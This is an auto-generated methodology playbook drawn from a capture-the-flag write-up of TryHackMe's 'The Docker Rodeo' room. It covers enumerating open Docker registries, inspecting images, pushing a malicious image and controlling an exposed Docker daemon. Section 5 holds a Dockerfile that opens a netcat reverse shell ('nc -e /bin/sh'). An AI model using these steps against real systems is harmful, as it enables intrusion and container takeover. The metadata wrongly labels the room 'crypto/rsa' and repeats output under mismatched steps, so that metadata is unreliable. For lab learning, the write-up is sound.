# The Docker Rodeo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5030079FE4B69334`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: The Docker Rodeo.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/The%20Docker%20Rodeo.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

The prerequisites for this room are a bit more complicated then most rooms, however, I'll detail every step of the way. 1.1. Getting Setup 1.1.1. I strongly recommend using the TryHackMe AttackBox for this room for the most reliable experience. 1.1.2. Deploy the Instance attached to this room and wait for the IP address to be displayed. Take note of the IP address for your deployed Instance: MACHINE_IP 1.2. Add your Instance IP address to /etc/hosts Once you have been given your IP address, you will need to create an entry in your /etc/hosts file with both the IP address and docker-rodeo.thm 1.2.1. sudo nano /etc/hosts 1.2.2. Add the entry so that it looks like the following: MACHINE_IP dock

## Concept

This task is a divider, please proceed onto the next task.

## Objective

Reproduce the documented solution for The Docker Rodeo and recover the flag.

## Prerequisites

- Install: sudo apt install ./dive_0.9.2_linux_amd64.deb

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Preface: Setting up Docker for this Room (Deploy #1)
- 1. Preface: Setting up Docker for this Room (Deploy #1) (command 2)
- 3.1. What is a Docker Registry?
- 3.2. Interacting with a Docker Registry

## Tools

nmap, curl, wget, netcat, python, file, openssl, git, docker

## Phases

### analysis: 1. Preface: Setting up Docker for this Room (Deploy #1)

The prerequisites for this room are a bit more complicated then most rooms, however, I'll detail every step of the way. 1.1. Getting Setup 1.1.1. I strongly recommend using the TryHackMe AttackBox for this room for the most reliable experience. 1.1.2. Deploy the Instance attached to this room and wait for the IP address to be displayed. Take note of the IP address for your deployed Instance: MACHINE_IP 1.2. Add your Instance IP address to /etc/hosts Once you have been given your IP address, you

Documented artifact:
{
  "insecure-registries" : ["docker-rodeo.thm:5000","docker-rodeo.thm:7000"]
}

**Expected:** 1.4.1. sudo systemctl stop docker
1.4.2. Wait for approximately 30 seconds
1.4.3. sudo systemctl start docker

### analysis: 1. Preface: Setting up Docker for this Room (Deploy #1) (command 2)

The prerequisites for this room are a bit more complicated then most rooms, however, I'll detail every step of the way. 1.1. Getting Setup 1.1.1. I strongly recommend using the TryHackMe AttackBox for this room for the most reliable experience. 1.1.2. Deploy the Instance attached to this room and wait for the IP address to be displayed. Take note of the IP address for your deployed Instance: MACHINE_IP 1.2. Add your Instance IP address to /etc/hosts Once you have been given your IP address, you

Documented artifact:
┌──(kali㉿kali)-[/etc/docker]
└─$ cat /etc/hosts  
{target_ip} webenum.thm
{target_ip} mysubdomain.webenum.thm
{target_ip} learning.webenum.thm
{target_ip} products.webenum.thm
{target_ip} Products.webenum.thm
{target_ip} wpscan.thm
{target_ip} blog.thm
{target_ip} erit.thm
{target_ip} docker-rodeo.thm

┌──(kali㉿kali)-[~]
└─$ cd /etc/docker 
                                                                                     
┌──(kali㉿kali)-[/etc/docker]
└─$ ls     
key.json

┌──(root㉿kali)-[/etc/docker]
└─# nano daemon.json
                                                                                     
┌──(root㉿kali)-[/etc/docker]
└─# cat daemon.json 
{
 "insecure-registries":["docker-rodeo.thm:5000","docker-rodeo.thm:7000"]
}

┌──(kali㉿kali)-[/etc/docker]
└─$ sudo systemctl stop docker 
Warning: Stopping docker.service, but it can still be activated by:
  docker.socket
                                                                                     
┌──

**Expected:** 1.4.1. sudo systemctl stop docker
1.4.2. Wait for approximately 30 seconds
1.4.3. sudo systemctl start docker

### analysis: 3.1. What is a Docker Registry?

Before we begin exploiting a Docker Registry, we need to first understand not only how we interact with them, but as to why they are so lucrative for us pentesters. If you're familiar with Git and services such as GitHub and Gitlab, this'll be a breeze. However, let's explain a bit further to ensure we're all on the same page. Docker Registries, at their fundamental, are used to store and provide published Docker images for use. Using repositories, creators of Docker images can switch between mu

```bash
docker pull rustscan/rustscan:1.8.0

 docker pull rustscan/rustscan:latest

┌──(kali㉿kali)-[~]
└─$ sudo docker pull rustscan/rustscan:latest
[sudo] password for kali:
latest: Pulling from rustscan/rustscan
339de151aab4: Pull complete
b393a686621b: Pull complete
3cf8a394b878: Pull complete
Digest: sha256:8ec1f92163e51259b9da5d7ebddb7973074cf7a014447547417e5ff278e24bec
Status: Downloaded newer image for rustscan/rustscan:latest
docker.io/rustscan/rustscan:latest

I've learnt about Docker registries
```

**Expected:** ┌──(kali㉿kali)-[~]
└─$ rustscan --version                                    
rustscan 2.0.0
                                                                                     
┌──(kali㉿kali)-[~]
└─$ nmap --version                       
Nmap version 7.92 ( https://nmap.org )
Platform: x86_64-pc-linux-gnu
Compiled with: liblua-5.3.6 openssl-3.0.5 libssh2-1.10.0 libz-1.2.11 libpcre-8.39 nmap-libpcap-1.7.3 nmap-libdnet-1.12 ipv6
Compiled without:
Available nsock engines: epoll poll select

──(kali㉿kali)-[~]
└─$ sudo apt install nmap 
Reading package lists... Done
Building dependency tree... Done
Reading state information... Done
The following additional packages will be installed:
  ncat nmap-common
Suggested packages:
  ndiff zenmap
The following packages will be upgraded:
  ncat nmap nmap-common
3 upgraded, 0 newly installed, 0 to remove and 513 not upgraded.
Need to get 6,676 kB of archives.
After this operation, 424 kB of additional disk space will be used.
Do you want to continue

### analysis: 3.2. Interacting with a Docker Registry

As with any system that we are going to be penetration testing, we need to enumerate the services running to understand any potential entry points. In our case, Docker Registry runs on port 5000 by default, however, this can be easily changed, so it is worth confirming via with a nmap scan like so: Not only is Nmap capable of discovering the Docker Registry, but also the API version - this is important to note for how we will interact with it. JavaScript Object Notation is an open standard file

Documented artifact:
getting tags

GET          http://docker-rodeo.thm:5000/v2/cmnatic/myapp1/tags/list

{
    "name": "cmnatic/myapp1",
    "tags": [
        "notsecure",
        "latest",
        "secured"
    ]
}

**Expected:** ┌──(kali㉿kali)-[~]
└─$ sudo nmap -sV {target_ip}                       
Starting Nmap 7.93 ( https://nmap.org ) at 2022-10-25 11:37 EDT
Nmap scan report for docker-rodeo.thm ({target_ip})
Host is up (0.33s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
5000/tcp open  http    Docker Registry (API: 2.0)
7000/tcp open  http    Docker Registry (API: 2.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 52.14 seconds
...
installing postman in kali linux
go to postman and download tar
https://genesis-z.github.io/postman-in-kali/

┌──(kali㉿kali)-[~/Downloads]
└─$ tar xvzf ~/Downloads/postman*.tar.gz -C /tmp/
.........................
Postman/app/locales/ja.pak
Postman/app/locales/he.pak
Postman/app/locales/ru.pak
Postman/Postman

┌──(kali㉿kali)-[~/Downloads]
└─$ cd /tmp                
                                                                                     
┌──(kali㉿kali)-[/tmp]
└─$ ls
Postman

┌──(kali㉿kali)

### analysis: 3.2. Interacting with a Docker Registry (command 2)

As with any system that we are going to be penetration testing, we need to enumerate the services running to understand any potential entry points. In our case, Docker Registry runs on port 5000 by default, however, this can be easily changed, so it is worth confirming via with a nmap scan like so: Not only is Nmap capable of discovering the Docker Registry, but also the API version - this is important to note for how we will interact with it. JavaScript Object Notation is an open standard file

Documented artifact:
GET ttp://docker-rodeo.thm:5000/v2/cmnatic/myapp1/manifests/notsecure

{
   "schemaVersion": 1,
   "name": "cmnatic/myapp1",
   "tag": "notsecure",
   "architecture": "amd64",
   "fsLayers": [
      {
         "blobSum": "sha256:6e9b6055dfc50d2c85f1d56a61686f0f155632ed00eb484f2faae99fcdde9bee"
      },
      {
         "blobSum": "sha256:a3ed95caeb02ffe68cdd9fd84406680ae93d633cb16422d00e8a7c22955b46d4"
      },
      {
         "blobSum": "sha256:4429b8d1a27b563a13bea19a39dc9cda477b77bb94dcf95236b80bfaeaddd4b9"
      }
   ],
   "history": [
      {
         "v1Compatibility": "{\"architecture\":\"amd64\",\"config\":{\"Hostname\":\"\",\"Domainname\":\"\",\"User\":\"\",\"AttachStdin\":false,\"AttachStdout\":false,\"AttachStderr\":false,\"Tty\":false,\"OpenStdin\":false,\"StdinOnce\":false,\"Env\":[\"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\"],\"Cmd\":[\"bash\"],\"ArgsEscaped\":true,\"Image\":\"sha256:bb3ff36f9b5eb9f8f32cf0584acac540428c04e7a

**Expected:** ┌──(kali㉿kali)-[~]
└─$ sudo nmap -sV {target_ip}                       
Starting Nmap 7.93 ( https://nmap.org ) at 2022-10-25 11:37 EDT
Nmap scan report for docker-rodeo.thm ({target_ip})
Host is up (0.33s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
5000/tcp open  http    Docker Registry (API: 2.0)
7000/tcp open  http    Docker Registry (API: 2.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 52.14 seconds
...
installing postman in kali linux
go to postman and download tar
https://genesis-z.github.io/postman-in-kali/

┌──(kali㉿kali)-[~/Downloads]
└─$ tar xvzf ~/Downloads/postman*.tar.gz -C /tmp/
.........................
Postman/app/locales/ja.pak
Postman/app/locales/he.pak
Postman/app/locales/ru.pak
Postman/Postman

┌──(kali㉿kali)-[~/Downloads]
└─$ cd /tmp                
                                                                                     
┌──(kali㉿kali)-[/tmp]
└─$ ls
Postman

┌──(kali㉿kali)

### analysis: 3.2. Interacting with a Docker Registry (command 3)

As with any system that we are going to be penetration testing, we need to enumerate the services running to understand any potential entry points. In our case, Docker Registry runs on port 5000 by default, however, this can be easily changed, so it is worth confirming via with a nmap scan like so: Not only is Nmap capable of discovering the Docker Registry, but also the API version - this is important to note for how we will interact with it. JavaScript Object Notation is an open standard file

Documented artifact:
Getting repositories

GET http://docker-rodeo.thm:7000/v2/_catalog

{
    "repositories": [
        "securesolutions/webserver"
    ]
}

Getting tags

GET http://docker-rodeo.thm:7000/v2/securesolutions/webserver/tags/list

{
    "name": "securesolutions/webserver",
    "tags": [
        "production"
    ]
}

Getting manifest file

GET  http://docker-rodeo.thm:7000/v2/securesolutions/webserver/manifests/production

{
   "schemaVersion": 1,
   "name": "securesolutions/webserver",
   "tag": "production",
   "architecture": "amd64",
   "fsLayers": [
      {
         "blobSum": "sha256:7a668bba7a1a84d9db8a2fb2826f777e64233780a110041db8d42b797515cf57"
      },
      {
         "blobSum": "sha256:bc4544ab6267aaf520480ea4cc98e3169d252eab631801ef199b1ded807f306d"
      },
      {
         "blobSum": "sha256:07813898d5e66ad253cf5bb594a47c6963a75412ee3562d212d3bc1e896ad62f"
      },
      {
         "blobSum": "sha256:fdbb44f75d5b29f06c779f6eec33e886d165053275497583a150c9c2

**Expected:** ┌──(kali㉿kali)-[~]
└─$ sudo nmap -sV {target_ip}                       
Starting Nmap 7.93 ( https://nmap.org ) at 2022-10-25 11:37 EDT
Nmap scan report for docker-rodeo.thm ({target_ip})
Host is up (0.33s latency).
Not shown: 997 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
5000/tcp open  http    Docker Registry (API: 2.0)
7000/tcp open  http    Docker Registry (API: 2.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 52.14 seconds
...
installing postman in kali linux
go to postman and download tar
https://genesis-z.github.io/postman-in-kali/

┌──(kali㉿kali)-[~/Downloads]
└─$ tar xvzf ~/Downloads/postman*.tar.gz -C /tmp/
.........................
Postman/app/locales/ja.pak
Postman/app/locales/he.pak
Postman/app/locales/ru.pak
Postman/Postman

┌──(kali㉿kali)-[~/Downloads]
└─$ cd /tmp                
                                                                                     
┌──(kali㉿kali)-[/tmp]
└─$ ls
Postman

┌──(kali㉿kali)

### analysis: 4. Vulnerability #2: Reverse Engineering Docker Images

We'll be following on from the previous vulnerability outlined in Task 3. "Abusing a Docker Registry". As we've discovered, we are able to query the Docker registry and the data contained within without needing to authenticate. Not only can we query Docker registries, but a fundamental feature of Docker is being able to download these repositories for someone to use themselves. This is known as an image; tools such as Dive to reverse engineer these images that we download. Without doing it justi

Documented artifact:
┌──(kali㉿kali)-[~]
└─$ sudo docker pull docker-rodeo.thm:5000/dive/example
Using default tag: latest
latest: Pulling from dive/example
bb79b6b2107f: Pull complete 
563c5c58c7e4: Pull complete 
d0bfbff8c909: Pull complete 
cadf54e21bb7: Pull complete 
4b40ce202545: Pull complete 
8344f1c4be8e: Pull complete 
6beebab80685: Pull complete 
Digest: sha256:7293ed88421ff1823a51d4d80eb98d5b55a1fdeda5ae91b043a9cdf621ed8184
Status: Downloaded newer image for docker-rodeo.thm:5000/dive/example:latest
docker-rodeo.thm:5000/dive/example:latest

### analysis: 4. Vulnerability #2: Reverse Engineering Docker Images (command 2)

We'll be following on from the previous vulnerability outlined in Task 3. "Abusing a Docker Registry". As we've discovered, we are able to query the Docker registry and the data contained within without needing to authenticate. Not only can we query Docker registries, but a fundamental feature of Docker is being able to download these repositories for someone to use themselves. This is known as an image; tools such as Dive to reverse engineer these images that we download. Without doing it justi

Documented artifact:
┌──(kali㉿kali)-[~]
└─$ sudo docker images                                 
REPOSITORY                           TAG       IMAGE ID       CREATED         SIZE
blockchain-demo                      latest    aa0a2a620e24   2 months ago    183MB
node                                 alpine    16b18c065537   2 months ago    166MB
rustscan/rustscan                    latest    32635bbf7b6c   15 months ago   41.7MB
docker-rodeo.thm:5000/dive/example   latest    398736241322   2 years ago     87.1MB

### analysis: 4. Vulnerability #2: Reverse Engineering Docker Images (command 3)

We'll be following on from the previous vulnerability outlined in Task 3. "Abusing a Docker Registry". As we've discovered, we are able to query the Docker registry and the data contained within without needing to authenticate. Not only can we query Docker registries, but a fundamental feature of Docker is being able to download these repositories for someone to use themselves. This is known as an image; tools such as Dive to reverse engineer these images that we download. Without doing it justi

Documented artifact:
installing dive

──(kali㉿kali)-[~]
└─$ wget https://github.com/wagoodman/dive/releases/download/v0.9.2/dive_0.9.2_linux_amd64.deb
sudo apt install ./dive_0.9.2_linux_amd64.deb

──(kali㉿kali)-[~]
└─$ dive 398736241322
Image Source: docker://398736241322
Fetching image... (this can take a while for large images)
Handler not available locally. Trying to pull '398736241322'...
Using default tag: latest
Got permission denied while trying to connect to the Docker daemon socket at unix:///var/run/docker.sock: Post "http://%2Fvar%2Frun%2Fdocker.sock/v1.24/images/create?fromImage=398736241322&tag=latest": dial unix /var/run/docker.sock: connect: permission denied
cannot fetch image
exit status 1
                                                                                     
┌──(kali㉿kali)-[~]
└─$ sudo dive 398736241322                                                          

Image Source: docker://398736241322
Fetching image... (this can take a while for large ima

### exploitation: 5. Vulnerability #3: Uploading Malicious Docker Images

Continuing with exploiting the vulnerable Docker Registry from Task 3. "Abusing a Docker Registry", we can upload (or push) our own images to a repository, containing malicious code. Repositories can have as little or as many tags as the owners wish. However, every repository is guaranteed to have a "latest" tag. This tag is a copy of the latest upload of an image. When a docker pull or docker run command is issued, Docker will first try to find a copy of the image (i.e. cmnatic/myapp1) on the h

Documented artifact:
┌──(kali㉿kali)-[~/docker_rodeo]
└─$ cat Dockerfile 
FROM debian:jessie-slim

RUN apt-get update -y
RUN apt-get install netcat -y

RUN nc -e /bin/sh {target_ip} 1337

┌──(kali㉿kali)-[~/docker_rodeo]
└─$ sudo docker build .                                 
Sending build context to Docker daemon  2.048kB
Step 1/4 : FROM debian:jessie-slim
jessie-slim: Pulling from library/debian
3cf890347392: Pull complete 
Digest: sha256:b9b0e7354098cbd534861d7532c082fb81cdb4d893303ba1f322f52c9e583cd2
Status: Downloaded newer image for debian:jessie-slim
 ---> 2045588e2542
Step 2/4 : RUN apt-get update -y
 ---> Running in 9ee9ce48cf0e
Get:1 http://security.debian.org jessie/updates InRelease [44.9 kB]
Ign http://deb.debian.org jessie InRelease
Get:2 http://deb.debian.org jessie-updates InRelease [16.3 kB]
Get:3 http://deb.debian.org jessie Release.gpg [1652 B]
Get:4 http://deb.debian.org jessie Release [77.3 kB]
Get:5 http://security.debian.org jessie/updates/main amd64 Packages [9

### exploitation: 6. Vulnerability #4: RCE via Exposed Docker Daemon

6.1. Unix Sockets 101 (no travel adapter required) If I were to mention the word "socket" you would most likely think of networking, right? Well, you're not wrong in doing so. With that said, what is often seldom discussed is UNIX sockets...Put simply, a UNIX socket accomplishes the same job as it's networking sibling - moving data, albeit all within the host itself by using the filesystem rather than networking interfaces/adapters; Interprocess Communication (IPC) is an essential part to an ope

Documented artifact:
┌──(kali㉿kali)-[~/docker_rodeo]
└─$ sudo docker ps -a          
CONTAINER ID   IMAGE                    COMMAND                  CREATED        STATUS                      PORTS     NAMES
b154d1c7b280   blockchain-demo:latest   "docker-entrypoint.s…"   2 months ago   Exited (137) 2 months ago             blockchain-demo-master_blockchain-demo_1
                                                                                     
┌──(kali㉿kali)-[~/docker_rodeo]
└─$ sudo docker -H tcp://{target_ip}:2375 ps
CONTAINER ID   IMAGE                  COMMAND                  CREATED         STATUS          PORTS                    NAMES
63b932f4d7d2   privileged-container   "/usr/sbin/sshd -D"      23 months ago   Up 10 minutes   0.0.0.0:2244->22/tcp     musing_stonebraker
2b28b54f56f6   namespaces             "/usr/sbin/sshd -D"      23 months ago   Up 10 minutes   0.0.0.0:2255->22/tcp     goofy_diffie
3d8fe1db6635   container-socket       "/usr/sbin/sshd -D"      23 mon

**Expected:** ┌──(kali㉿kali)-[/etc/docker]
└─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Nmap? More like slowmap.🐢

[~] The config file is expected to be at "/home/kali/.rustscan.toml"
[~] Automatically increasing ulimit value to 5500.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:22
Open {target_ip}:2244
Open {target_ip}:2255
Open {target_ip}:2233
Open {target_ip}:2375
Open {target_ip}:5000
Open {target_ip}:7000
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p 
...
┌──(kali㉿kali)-[/etc/docker]
└─$ curl http://{target_ip}:2375/version    
{"Platform":{"Name":"Docker Engine - Community"},"Components":[{"Name":"Engine","Version":"19.03.13","Details":{"ApiVer

### exploitation: 6. Vulnerability #4: RCE via Exposed Docker Daemon (command 2)

6.1. Unix Sockets 101 (no travel adapter required) If I were to mention the word "socket" you would most likely think of networking, right? Well, you're not wrong in doing so. With that said, what is often seldom discussed is UNIX sockets...Put simply, a UNIX socket accomplishes the same job as it's networking sibling - moving data, albeit all within the host itself by using the filesystem rather than networking interfaces/adapters; Interprocess Communication (IPC) is an essential part to an ope

Documented artifact:
┌──(kali㉿kali)-[~/docker_rodeo]
└─$ sudo systemctl stop docker 
Warning: Stopping docker.service, but it can still be activated by:
  docker.socket
                                                                                     
┌──(kali㉿kali)-[~/docker_rodeo]
└─$ sudo docker stop b154d1c7b280
b154d1c7b280
                                                                                     
┌──(kali㉿kali)-[~/docker_rodeo]
└─$ sudo docker ps -a            
CONTAINER ID   IMAGE                    COMMAND                  CREATED        STATUS                      PORTS     NAMES
b154d1c7b280   blockchain-demo:latest   "docker-entrypoint.s…"   2 months ago   Exited (137) 2 months ago             blockchain-demo-master_blockchain-demo_1

┌──(kali㉿kali)-[~/docker_rodeo]
└─$ sudo docker ps   
CONTAINER ID   IMAGE     COMMAND   CREATED   STATUS    PORTS     NAMES

┌──(kali㉿kali)-[~/docker_rodeo]
└─$ sudo systemctl start docker  

┌──(kali㉿kali)-[~/docker_rodeo]
└─$

**Expected:** ┌──(kali㉿kali)-[/etc/docker]
└─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Nmap? More like slowmap.🐢

[~] The config file is expected to be at "/home/kali/.rustscan.toml"
[~] Automatically increasing ulimit value to 5500.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:22
Open {target_ip}:2244
Open {target_ip}:2255
Open {target_ip}:2233
Open {target_ip}:2375
Open {target_ip}:5000
Open {target_ip}:7000
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p 
...
┌──(kali㉿kali)-[/etc/docker]
└─$ curl http://{target_ip}:2375/version    
{"Platform":{"Name":"Docker Engine - Community"},"Components":[{"Name":"Engine","Version":"19.03.13","Details":{"ApiVer

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `The Docker Rodeo.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/The%20Docker%20Rodeo.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
